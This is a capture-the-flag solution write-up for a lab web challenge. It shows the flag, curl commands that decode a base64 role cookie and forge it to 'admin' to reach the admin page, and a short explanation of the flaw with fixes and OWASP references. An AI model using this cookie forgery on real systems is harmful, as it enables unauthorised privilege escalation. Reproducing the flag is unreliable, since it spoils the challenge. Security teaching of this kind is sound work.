# Portal — solution

```
rectf26{c00k13s_4r3_n0t_4uth3nt1c4t10n}
```

## 1. Sign in and look at the cookie

```bash
curl -i -X POST http://host:8102/login -d user=guest
# Set-Cookie: pd_auth=eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiZ3Vlc3QifQ%3D%3D
```

That value is base64 — the `%3D%3D` is URL-encoded `==` padding:

```bash
echo 'eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiZ3Vlc3QifQ==' | base64 -d
# {"user":"guest","role":"guest"}
```

The server is not keeping a session at all: it is trusting a JSON object the
client sends back.

## 2. Change the role

```bash
FORGED=$(echo -n '{"user":"guest","role":"admin"}' | base64 -w0)
curl -s -b "pd_auth=$FORGED" http://host:8102/admin
```

```
welcome back, guest
rectf26{c00k13s_4r3_n0t_4uth3nt1c4t10n}
```

## 3. Why this is broken access control, not "just a cookie"

The check is `role == 'admin'` on a value the request carries. There is nothing
to guess and nothing to break: the server asks the client what privileges it
should have, and the client answers. Base64 is an encoding, not a signature.

Three fixes, in increasing order of effort:

* keep the session server-side (an id in the cookie, the data in a store);
* or sign the cookie (HMAC with a server key) and reject anything that does not
  verify — "encode it with base64" is not signing;
* and check authorisation on the server for every action regardless of what the
  token claims.

## 4. Where this leads next

The same bug with a *signed* cookie means attacking the signature (weak key,
`alg: none`, key confusion); with a server-side session it means fixation or
prediction. Those are the medium and hard versions, and they all start with the
same question: what does the server trust, and does it have to?

## 5. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py --url http://127.0.0.1:8102
```

## References

* OWASP WSTG, *Testing for Cookies Attributes* and *Bypassing Authorization
  Schema*:
  <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/02-Testing_for_Cookies_Attributes>
* PortSwigger, *Access control vulnerabilities* — vertical privilege escalation
  via client-side state: <https://portswigger.net/web-security/access-control>
* OWASP Top 10 A01:2021, *Broken Access Control*:
  <https://owasp.org/Top10/A01_2021-Broken_Access_Control/>
* OWASP Juice Shop, *Admin Section* — the same idea in a well-known
  deliberately vulnerable app: <https://pwning.owasp-juice.shop/>
